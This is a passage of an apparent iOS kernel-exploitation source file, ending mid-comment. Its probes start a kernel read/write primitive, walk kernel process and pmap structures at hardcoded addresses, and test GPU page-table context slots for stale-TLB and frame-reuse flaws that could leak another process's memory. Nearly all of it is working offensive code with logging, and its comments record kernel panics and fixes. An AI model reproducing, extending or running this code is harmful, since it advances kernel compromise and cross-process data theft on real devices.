                for (int i=0;i<128;++i) krw_kreadbuf(TTBAT+(uint64_t)i*8,&before[i],8);

                // build envp = environ + child flag
                int nenv=0; while (environ[nenv]) nenv++;
                char **envp = calloc((size_t)nenv+2, sizeof(char*));
                for (int i=0;i<nenv;++i) envp[i]=environ[i];
                envp[nenv] = (char*)"CTX_RACE11_CHILD=1";
                envp[nenv+1] = NULL;
                char *av[] = { exe, NULL };
                pid_t kid = 0;
                int rc = posix_spawn(&kid, exe, NULL, NULL, av, envp);
                free(envp);
                if (rc != 0) { PLog(@"gen%d spawn fail rc=%d", gen, rc); break; }
                PLog(@"gen%d spawned pid=%d", gen, kid);

                // wait for child ready marker (max 6s)
                uint64_t t0=mach_absolute_time(); BOOL ready=NO;
                while (1) {
                    uint64_t el=(mach_absolute_time()-t0)*tb.numer/tb.denom/1000000;
                    if (el>6000) break;
                    if ([[NSFileManager defaultManager] fileExistsAtPath:CR11MarkerPath()]) { ready=YES; break; }
                    usleep(2000);
                }
                if (!ready) { PLog(@"gen%d child never ready", gen); int ws; waitpid(kid,&ws,0); continue; }

                // find the newly-valid slot = ep10 SET
                uint64_t now[128]; memset(now,0,sizeof now);
                for (int i=0;i<128;++i) krw_kreadbuf(TTBAT+(uint64_t)i*8,&now[i],8);
                int slot=-1;
                for (int c=0;c<64;++c)
                    if ((now[c*2]&1) && !(before[c*2]&1)) { slot=c; break; }
                if (slot<0) { PLog(@"gen%d no new valid slot", gen); int ws; waitpid(kid,&ws,0); continue; }
                uint64_t d0=now[slot*2], d1=now[slot*2+1];
                uint64_t phys0=d0 & 0x3FFFFFFC000ULL, phys1=d1 & 0x3FFFFFFC000ULL;
                PLog(@"gen%d SET ctx[%d] d0=%016llx d1=%016llx phys0=%#llx phys1=%#llx",
                     gen, slot, d0, d1, phys0, phys1);
                // frame reuse check
                for (int h=0;h<nHist;++h)
                    if (histPhys[h]==phys0 || histPhys[h]==phys1) {
                        reuseEvents++;
                        PLog(@"  ** FRAME REUSE gen%d phys %#llx seen before (hist idx %d)", gen, phys0, h);
                    }
                if (nHist<32) { histPhys[nHist++]=phys0; }
                if (nHist<32) { histPhys[nHist++]=phys1; }
                UATWriteReport(@"ctx_race11.log");

                // tight-sample across child death: time the REMOVE
                uint64_t tExitWatch=mach_absolute_time();
                uint64_t prev=d0; int removed=0; uint64_t removeMs=0;
                while (1) {
                    uint64_t el=(mach_absolute_time()-tExitWatch)*tb.numer/tb.denom/1000000;
                    if (el>3000) break;
                    uint64_t c0=0,c1=0;
                    krw_kreadbuf(TTBAT+(uint64_t)slot*16,&c0,8);
                    krw_kreadbuf(TTBAT+(uint64_t)slot*16+8,&c1,8);
                    if (c0!=prev) {
                        PLog(@"gen%d t+%llums ctx[%d] %016llx -> %016llx valid %llu->%llu d1=%016llx",
                             gen, el, slot, prev, c0, prev&1, c0&1, c1);
                        if (!(c0&1) && (prev&1)) { removed=1; removeMs=el;
                            PLog(@"  ** REMOVE observed gen%d at t+%llums phys preserved=%#llx",
                                 gen, el, c0 & 0x3FFFFFFC000ULL); }
                        prev=c0;
                        UATWriteReport(@"ctx_race11.log");
                    }
                    if (removed) break;
                }
                int ws=0; waitpid(kid,&ws,0);
                PLog(@"gen%d done removed=%d removeMs=%llu childStatus=%#x", gen, removed, removeMs, ws);
                UATWriteReport(@"ctx_race11.log");
            }
            PLog(@"CTX_RACE11 summary: generations=8 frameReuseEvents=%d", reuseEvents);
            PLog(@"CTX_RACE11 done");
            UATWriteReport(@"ctx_race11.log");
            exit(0);
        }
    });
}

__attribute__((constructor(113)))
static void CtxRace11Ctor(void){ CtxRace11Entry(); }

// ============================================================================
// CTX-RACE12: cross-generation stale GMMU TLB test (ctx-id reuse).
//   ep10 SET / ep11 REMOVE do zero GMMU TLBI (offline 24A437 RE, 2026-12-30):
//   ep11 only clears TTBAT valid bit and issues a CPU TLBI by ASID; the GPU's
//   own TLB is never told. The 6-gen experiment proved the TTBAT ctx slot
//   (ctx[10]) is reused across generations with a NEW root PA each time.
//   Question: does the GMMU TLB keep a translation cached under that ASID/VA
//   from the previous generation, so the next generation's GPU access at the
//   same GPU VA reads the previous generation's physical page?
//   Gen N:  GPU reads buffer at GPU VA V (fills GMMU TLB under ASID=ctx slot),
//           records V / canary / slot, exits -> ep11 REMOVE (no GMMU TLBI).
//   Gen N+1: new Metal buffer; if gpuAddress == V, CPU fills NEW canary, GPU
//           reads: result == OLD canary => stale GMMU translation hit.
//   Launch with env CTX_RACE12=1.
// ============================================================================
static void CtxRace12Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--ctx-race12") == 0) hit = YES;
    if (!hit && getenv("CTX_RACE12") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"CTX_RACE12 begin pid=%d", getpid());
            UATWriteReport(@"ctx_race12.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            uint64_t TTBAT = 0;
            krw_kreadbuf(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            PLog(@"KRW ready slide=%#llx sess=%d TTBAT=%#llx", slide, sess, TTBAT);
            if (!TTBAT) { PLog(@"TTBAT null"); exit(2); }

            uint64_t before[128]; memset(before, 0, sizeof before);
            for (int i = 0; i < 128; ++i) krw_kreadbuf(TTBAT + (uint64_t)i * 8, &before[i], 8);

            NSString *statePath = DocumentsPath(@"cr12_state.txt");
            NSString *prev = [NSString stringWithContentsOfFile:statePath
                                                      encoding:NSUTF8StringEncoding error:nil];
            uint64_t prevVA = 0, prevCanary = 0;
            int prevGen = 0, prevSlot = -1;
            if (prev.length) {
                for (NSString *p in [prev componentsSeparatedByString:@" "]) {
                    if ([p hasPrefix:@"va="]) prevVA = strtoull(p.UTF8String + 3, NULL, 16);
                    else if ([p hasPrefix:@"canary="]) prevCanary = strtoull(p.UTF8String + 7, NULL, 16);
                    else if ([p hasPrefix:@"gen="]) prevGen = atoi(p.UTF8String + 4);
                    else if ([p hasPrefix:@"slot="]) prevSlot = atoi(p.UTF8String + 5);
                }
            }
            PLog(@"prev state gen=%d va=%#llx canary=%#llx slot=%d present=%d",
                 prevGen, prevVA, prevCanary, prevSlot, prev.length ? 1 : 0);

            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            if (!dev) { PLog(@"no Metal device"); exit(3); }
            id<MTLCommandQueue> q = [dev newCommandQueue];
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void rd(device uint* p[[buffer(0)]], device uint* o[[buffer(1)]], uint g[[thread_position_in_grid]]){ o[g]=p[g]; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            if (!lib) { PLog(@"lib err %@", err); exit(4); }
            id<MTLComputePipelineState> pso =
              [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"rd"] error:&err];
            if (!pso) { PLog(@"pso err %@", err); exit(5); }
            const NSUInteger N = 64;
            id<MTLBuffer> buf = [dev newBufferWithLength:N * 4 options:MTLResourceStorageModeShared];
            id<MTLBuffer> out = [dev newBufferWithLength:N * 4 options:MTLResourceStorageModeShared];
            if (!buf || !out) { PLog(@"buffer alloc fail"); exit(6); }
            uint64_t gva = (uint64_t)buf.gpuAddress;
            uint64_t gen = (uint64_t)time(NULL);
            uint64_t canary = 0xC12C000000000000ULL | ((gen & 0xFFFFFFFFULL) << 8) | 0xA5;
            PLog(@"GEN metal gva=%#llx canary=%#llx", gva, canary);

            uint64_t after[128]; memset(after, 0, sizeof after);
            for (int i = 0; i < 128; ++i) krw_kreadbuf(TTBAT + (uint64_t)i * 8, &after[i], 8);
            int newSlot = -1;
            for (int c = 0; c < 64; ++c)
                if ((after[c * 2] & 1) && !(before[c * 2] & 1)) { newSlot = c; break; }
            PLog(@"slot after create: %d", newSlot);

            uint32_t *cp = (uint32_t *)buf.contents;
            uint32_t *op = (uint32_t *)out.contents;
            uint32_t oldw = (uint32_t)(canary & 0xFFFFFFFFu);
            for (NSUInteger i = 0; i < N; ++i) cp[i] = oldw ^ (uint32_t)i;
            memset(out.contents, 0, N * 4);
            {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:buf offset:0 atIndex:0];
                [en setBuffer:out offset:0 atIndex:1];
                [en dispatchThreads:MTLSizeMake(N, 1, 1) threadsPerThreadgroup:MTLSizeMake(N, 1, 1)];
                [en endEncoding];
                [cb commit];
                [cb waitUntilCompleted];
                PLog(@"gen GPU read status=%lu", (unsigned long)cb.status);
            }
            int same = 0;
            for (NSUInteger i = 0; i < N; ++i) if (op[i] == cp[i]) same++;
            PLog(@"gen GPU read verify %d/%lu first=%08x", same, (unsigned long)N, op[0]);

            memset(after, 0, sizeof after);
            for (int i = 0; i < 128; ++i) krw_kreadbuf(TTBAT + (uint64_t)i * 8, &after[i], 8);
            newSlot = -1;
            for (int c = 0; c < 64; ++c)
                if ((after[c * 2] & 1) && !(before[c * 2] & 1)) { newSlot = c; break; }
            uint64_t d0 = (newSlot >= 0) ? after[newSlot * 2] : 0;
            PLog(@"slot after submit: %d d0=%016llx", newSlot, d0);

            if (prev.length) {
                PLog(@"XGEN prevVA=%#llx curVA=%#llx vaMatch=%d prevSlot=%d curSlot=%d slotMatch=%d",
                     prevVA, gva, prevVA == gva ? 1 : 0, prevSlot, newSlot,
                     prevSlot == newSlot ? 1 : 0);
                if (prevVA == gva) {
                    uint32_t neww = (uint32_t)((canary ^ 0xFFFFFFFFULL) & 0xFFFFFFFFu);
                    for (NSUInteger i = 0; i < N; ++i) cp[i] = neww ^ (uint32_t)i;
                    memset(out.contents, 0, N * 4);
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                    [en setComputePipelineState:pso];
                    [en setBuffer:buf offset:0 atIndex:0];
                    [en setBuffer:out offset:0 atIndex:1];
                    [en dispatchThreads:MTLSizeMake(N, 1, 1) threadsPerThreadgroup:MTLSizeMake(N, 1, 1)];
                    [en endEncoding];
                    [cb commit];
                    [cb waitUntilCompleted];
                    uint32_t prevw = (uint32_t)(prevCanary & 0xFFFFFFFFu);
                    int oldHit = 0, newHit = 0, other = 0;
                    for (NSUInteger i = 0; i < N; ++i) {
                        if (op[i] == (prevw ^ (uint32_t)i)) oldHit++;
                        else if (op[i] == (neww ^ (uint32_t)i)) newHit++;
                        else other++;
                    }
                    PLog(@"XGEN VERDICT oldHit=%d newHit=%d other=%d first=%08x oldExpect=%08x newExpect=%08x",
                         oldHit, newHit, other, op[0], prevw ^ 0u, neww ^ 0u);
                    if (oldHit > 0) PLog(@"XGEN ** STALE GMMU TLB HIT **");
                    else PLog(@"XGEN no stale hit (clean new translation)");
                } else {
                    PLog(@"XGEN VA_MISMATCH -> cannot conclude");
                }
            }

            NSString *state = [NSString stringWithFormat:@"va=%#llx canary=%#llx gen=%llu slot=%d\n",
                               gva, canary, gen, newSlot];
            [state writeToFile:statePath atomically:YES encoding:NSUTF8StringEncoding error:nil];
            PLog(@"CTX_RACE12 done");
            UATWriteReport(@"ctx_race12.log");
            exit(0);
        }
    });
}

__attribute__((constructor(114)))
static void CtxRace12Ctor(void){ CtxRace12Entry(); }

// ============================================================================
// GMMU_WALK13: read-only KRW reconnaissance of the GPU page-table path.
//   Goal: with KRW in hand, resolve our own pmap rootVA/rootPA (delta), locate
//   the TTBAT ctx descriptor for our Metal connection, read the GPU page-table
//   root through the physical aperture alias, and find the leaf PTE that maps
//   our MTLBuffer's GPU VA. No writes, no TTBAT mutation.
//   Launch with env GMMU_WALK13=1.
// ============================================================================
static void GmmuWalk13Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--gmmu-walk13") == 0) hit = YES;
    if (!hit && getenv("GMMU_WALK13") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"GMMU_WALK13 begin pid=%d", getpid());
            UATWriteReport(@"gmmu_walk13.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            BOOL sess = (krw_kread_bulk_session_begin() == 0);
            PLog(@"KRW ready slide=%#llx sess=%d", slide, sess);

            // ---- pmap root VA/PA via proc chain ----
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadPtr(layout.allproc + slide, &head)) { PLog(@"allproc read fail"); exit(3); }
            uint64_t selfProc = 0;
            int32_t selfPid = getpid();
            uint64_t cur = head;
            for (int i = 0; cur && i < 4096; ++i) {
                int32_t pid = -1;
                if (!KRead(cur + layout.procPidOffset, &pid, sizeof pid)) break;
                if (pid == selfPid) { selfProc = cur; break; }
                uint64_t nxt = 0;
                if (!KReadPtr(cur, &nxt)) break;
                cur = nxt;
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0, rootVA = 0, rootPA = 0;
            if (!KReadPtr(selfProc + layout.procROOffset, &procRO) ||
                !KReadPtr(procRO + 0x8, &task) ||
                !KReadPtr(task + 0x28, &map) ||
                !KReadPtr(map + 0x58, &pmap) ||
                !KRead(pmap, &rootVA, 8) || !KRead(pmap + 8, &rootPA, 8)) {
                PLog(@"proc chain fail procRO=%#llx task=%#llx map=%#llx pmap=%#llx",
                     procRO, task, map, pmap);
                exit(5);
            }
            uint64_t delta = rootVA - rootPA;
            PLog(@"PROC self=%#llx procRO=%#llx task=%#llx map=%#llx pmap=%#llx rootVA=%#llx rootPA=%#llx delta=%#llx",
                 selfProc, procRO, task, map, pmap, rootVA, rootPA, delta);

            // ---- vm_page globals (from vm_page_bootstrap disasm) ----
            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            KRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            KRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            KRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            PLog(@"VMGLOB firstPnum=%#x pagesPtr=%#llx pagesEnd=%#llx count=%llu",
                 firstPnum, pagesPtr, pagesEnd, (unsigned long long)((pagesEnd - pagesPtr) / 0x40));

            // ---- Metal buffer + user page walk ----
            id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
            if (!dev) { PLog(@"no Metal"); exit(6); }
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLBuffer> buf = [dev newBufferWithLength:65536 options:MTLResourceStorageModeShared];
            if (!buf) { PLog(@"buffer fail"); exit(7); }
            uint64_t uva = (uint64_t)buf.contents;
            uint64_t gva = (uint64_t)buf.gpuAddress;
            PLog(@"BUF userVA=%#llx gpuVA=%#llx", uva, gva);

            // walk user page table: shifts 36/25/14, tableMask 0x0000ffffffffc000
            const uint64_t tableMask = 0x0000ffffffffc000ULL;
            uint64_t tableVA = rootVA;
            uint64_t ptes[3] = {0, 0, 0};
            int walkOk = 1;
            for (int level = 0; level < 3; ++level) {
                uint64_t idx = (uva >> (level == 0 ? 36 : (level == 1 ? 25 : 14))) & 0x7ffULL;
                uint64_t e = 0;
                if (!KRead(tableVA + idx * 8, &e, 8)) { walkOk = 0; break; }
                ptes[level] = e;
                if ((e & 3) != 3) { walkOk = 0; break; }
                if (level < 2) tableVA = (e & tableMask) + delta;
            }
            PLog(@"UWALK ok=%d L0=%#llx L1=%#llx L2=%#llx", walkOk, ptes[0], ptes[1], ptes[2]);
            uint64_t bufPA = (walkOk) ? (ptes[2] & tableMask) : 0;
            PLog(@"BUF phys=%#llx (managed=%d)", bufPA,
                 (bufPA && (uint32_t)(bufPA >> 14) >= firstPnum) ? 1 : 0);

            // ---- TTBAT + GPU root page ----
            uint64_t TTBAT = 0;
            KRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
            PLog(@"TTBAT=%#llx", TTBAT);
            uint64_t before[128]; memset(before, 0, sizeof before);
            for (int i = 0; i < 128; ++i) KRead(TTBAT + (uint64_t)i * 8, &before[i], 8);

            // commit one tiny compute to make sure ctx is live
            NSError *err = nil;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device uint* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ o[g]=g; }\n";
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
            id<MTLBuffer> outb = [dev newBufferWithLength:256 options:MTLResourceStorageModeShared];
            if (pso) {
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:outb offset:0 atIndex:0];
                [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding]; [cb commit]; [cb waitUntilCompleted];
            }
            uint64_t after[128]; memset(after, 0, sizeof after);
            for (int i = 0; i < 128; ++i) KRead(TTBAT + (uint64_t)i * 8, &after[i], 8);
            int slot = -1;
            for (int c = 0; c < 64; ++c)
                if ((after[c*2] & 1) && !(before[c*2] & 1)) { slot = c; break; }
            if (slot < 0) {
                for (int c = 0; c < 64; ++c)
                    if (after[c*2] & 1) { slot = c; PLog(@"no new slot; first valid ctx=%d", c); break; }
            }
            uint64_t d0 = (slot >= 0) ? after[slot*2] : 0;
            uint64_t d1 = (slot >= 0) ? after[slot*2+1] : 0;
            uint64_t gpuRootPA = d0 & 0x3FFFFFFC000ULL;
            PLog(@"CTX slot=%d d0=%016llx d1=%016llx gpuRootPA=%#llx", slot, d0, d1, gpuRootPA);

            if (gpuRootPA) {
                uint64_t alias = gpuRootPA + delta;
                uint64_t page[2048];
                memset(page, 0, sizeof page);
                if (KRead(alias, page, 0x4000)) {
                    int nz = 0, valid = 0;
                    for (int i = 0; i < 2048; ++i) { if (page[i]) nz++; if ((page[i] & 3) == 3) valid++; }
                    PLog(@"GPUROOT alias=%#llx nz=%d valid=%d e0=%016llx e1=%016llx e2=%016llx e3=%016llx",
                         alias, nz, valid, page[0], page[1], page[2], page[3]);
                    // scan all entries for any PTE whose PA == bufPA or whose index matches gva
                    for (int i = 0; i < 2048; ++i) {
                        uint64_t e = page[i];
                        if (!e) continue;
                        uint64_t pa = e & tableMask;
                        if (pa == bufPA) PLog(@"  HIT root[%d]=%016llx pa==bufPA", i, e);
                    }
                    // dump first 16 nonzero entries
                    int shown = 0;
                    for (int i = 0; i < 2048 && shown < 16; ++i) {
                        if (page[i]) { PLog(@"  root[%4d]=%016llx", i, page[i]); shown++; }
                    }
                } else {
                    PLog(@"GPUROOT read FAIL alias=%#llx err=%@", alias, krw_last_error());
                }
            }
            PLog(@"GMMU_WALK13 done");
            UATWriteReport(@"gmmu_walk13.log");
            exit(0);
        }
    });
}

__attribute__((constructor(115)))
static void GmmuWalk13Ctor(void){ GmmuWalk13Entry(); }

// ============================================================================
// PMAP_DUMP14: dump self pmap/task structs to locate the real pmap root fields
// on T8150/24A437 (rootVA from krw.m offsets did not normalize as a 42-bit
// kernel VA). Read-only.
// ============================================================================
static void PmapDump14Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--pmap-dump14") == 0) hit = YES;
    if (!hit && getenv("PMAP_DUMP14") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"PMAP_DUMP14 begin pid=%d", getpid());
            UATWriteReport(@"pmap_dump14.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0, selfProc = 0;
            KReadPtr(layout.allproc + slide, &head);
            int32_t selfPid = getpid();
            uint64_t cur = head;
            for (int i = 0; cur && i < 4096; ++i) {
                int32_t pid = -1;
                if (!KRead(cur + layout.procPidOffset, &pid, sizeof pid)) break;
                if (pid == selfPid) { selfProc = cur; break; }
                uint64_t nxt = 0; if (!KReadPtr(cur, &nxt)) break; cur = nxt;
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(3); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            KReadPtr(selfProc + layout.procROOffset, &procRO);
            KReadPtr(procRO + 0x8, &task);
            KReadPtr(task + 0x28, &map);
            KReadPtr(map + 0x58, &pmap);
            PLog(@"proc=%#llx procRO=%#llx task=%#llx map=%#llx pmap=%#llx",
                 selfProc, procRO, task, map, pmap);
            uint64_t buf[32];
            memset(buf, 0, sizeof buf);
            if (KRead(pmap, buf, sizeof buf)) {
                for (int i = 0; i < 32; i += 2)
                    PLog(@"pmap+%02x: %016llx %016llx", i * 8, buf[i], buf[i+1]);
            }
            memset(buf, 0, sizeof buf);
            if (KRead(task, buf, sizeof buf)) {
                for (int i = 0; i < 32; i += 2)
                    PLog(@"task+%02x: %016llx %016llx", i * 8, buf[i], buf[i+1]);
            }
            // candidate: scan pmap first 0x100 for kernel-ish pointers
            for (int i = 0; i < 32; ++i) {
                uint64_t v = buf[i];
                (void)v;
            }
            PLog(@"PMAP_DUMP14 done");
            UATWriteReport(@"pmap_dump14.log");
            exit(0);
        }
    });
}
__attribute__((constructor(116)))
static void PmapDump14Ctor(void){ PmapDump14Entry(); }

// ============================================================================
// PMAP_DUMP15: tag-preserving pointer walk (fix for PMAP_DUMP14 MTE panic).
//   KReadPtr applies XPACD which corrupts the MTE tag nibble on T8150 wide-VA
//   heap pointers (0xf8... -> 0xfa/0xfb...). This probe reads pointers raw and
//   canonicalizes with kptr_strip semantics (mask low 42 bits, sign-extend
//   bit 41, PRESERVE raw tag nibble 59:56). Read-only.
//   Launch with env PMAP_DUMP15=1.
// ============================================================================
static uint64_t KeepTagCanon(uint64_t raw)
{
    if (!raw) return 0;
    uint64_t v = raw & 0x3FFFFFFFFFFULL;
    if (v & (1ULL << 41)) v |= 0xFFFFFC0000000000ULL;
    return (v & ~0x0F00000000000000ULL) | (raw & 0x0F00000000000000ULL);
}

static BOOL KReadRawPtr(uint64_t addr, uint64_t *out)
{
    uint64_t raw = 0;
    if (!KRead(addr, &raw, 8)) return NO;
    *out = KeepTagCanon(raw);
    return YES;
}

static void PmapDump15Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--pmap-dump15") == 0) hit = YES;
    if (!hit && getenv("PMAP_DUMP15") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"PMAP_DUMP15 begin pid=%d", getpid());
            UATWriteReport(@"pmap_dump15.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }

            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!KRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0;
                if (!KReadRawPtr(proc, &nxt)) break;
                proc = nxt;
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            KReadRawPtr(selfProc + layout.procROOffset, &procRO);
            KReadRawPtr(procRO + 0x8, &task);
            KReadRawPtr(task + 0x28, &map);
            KReadRawPtr(map + 0x58, &pmap);
            PLog(@"TAGGED selfProc=%#llx procRO=%#llx task=%#llx map=%#llx pmap=%#llx",
                 selfProc, procRO, task, map, pmap);

            uint64_t buf[32];
            memset(buf, 0, sizeof buf);
            if (KRead(pmap, buf, sizeof buf)) {
                for (int i = 0; i < 32; i += 2)
                    PLog(@"pmap+%02x: %016llx %016llx", i * 8, buf[i], buf[i+1]);
                for (int i = 0; i < 32; ++i) {
                    uint64_t v = buf[i];
                    uint64_t low = v & 0x3FFFFFFFFFFULL;
                    if (low && (low >> 40) == 0x3ff)  // sign-extended kernel-ish
                        PLog(@"  pmap[%d] kernel-like %016llx -> canon %016llx",
                             i, v, KeepTagCanon(v));
                }
            } else {
                PLog(@"pmap read FAIL err=%@", krw_last_error());
            }
            memset(buf, 0, sizeof buf);
            if (KRead(task, buf, sizeof buf)) {
                for (int i = 0; i < 32; i += 2)
                    PLog(@"task+%02x: %016llx %016llx", i * 8, buf[i], buf[i+1]);
            }
            PLog(@"PMAP_DUMP15 done");
            UATWriteReport(@"pmap_dump15.log");
            exit(0);
        }
    });
}
__attribute__((constructor(117)))
static void PmapDump15Ctor(void){ PmapDump15Entry(); }

// ============================================================================
// PMAP_DUMP16: safe single-qword tagged reads of pmap struct to map layout.
//   PMAP_DUMP14/15 panicked because multi-qword KRead across the struct hit a
//   tagged granule mismatch mid-buffer. This version reads one qword at a time
//   with an 8-byte KRead and logs raw values; if a single qword fails it stops
//   instead of continuing (no panic expected for readable granules).
//   Launch with env PMAP_DUMP16=1.
// ============================================================================
static void PmapDump16Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--pmap-dump16") == 0) hit = YES;
    if (!hit && getenv("PMAP_DUMP16") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"PMAP_DUMP16 begin pid=%d", getpid());
            UATWriteReport(@"pmap_dump16.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }

            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!KRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0;
                if (!KReadRawPtr(proc, &nxt)) break;
                proc = nxt;
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            KReadRawPtr(selfProc + layout.procROOffset, &procRO);
            KReadRawPtr(procRO + 0x8, &task);
            KReadRawPtr(task + 0x28, &map);
            KReadRawPtr(map + 0x58, &pmap);
            PLog(@"TAGGED selfProc=%#llx procRO=%#llx task=%#llx map=%#llx pmap=%#llx",
                 selfProc, procRO, task, map, pmap);

            // First qword of pmap = rootVA? read 8 bytes only.
            for (int i = 0; i < 16; ++i) {
                uint64_t v = 0;
                BOOL ok = KRead(pmap + (uint64_t)i * 8, &v, 8);
                PLog(@"pmap+%02x: ok=%d %016llx", i * 8, ok, v);
                if (!ok) break;
            }
            PLog(@"PMAP_DUMP16 done");
            UATWriteReport(@"pmap_dump16.log");
            exit(0);
        }
    });
}
__attribute__((constructor(118)))
static void PmapDump16Ctor(void){ PmapDump16Entry(); }

// ============================================================================
// GMMU_WALK14: 47-bit VA canonicalization + raw krw_kreadbuf page-table walk.
//   PMAP_DUMP16 showed pmap+0 rootVA=0xfffffdf1... (47-bit canonical, NOT
//   0xfffffe... window). jb_probe KRead() rejects <0xfffffe0000000000, which
//   is why GMMU_WALK13's alias read "failed". This probe calls krw_kreadbuf
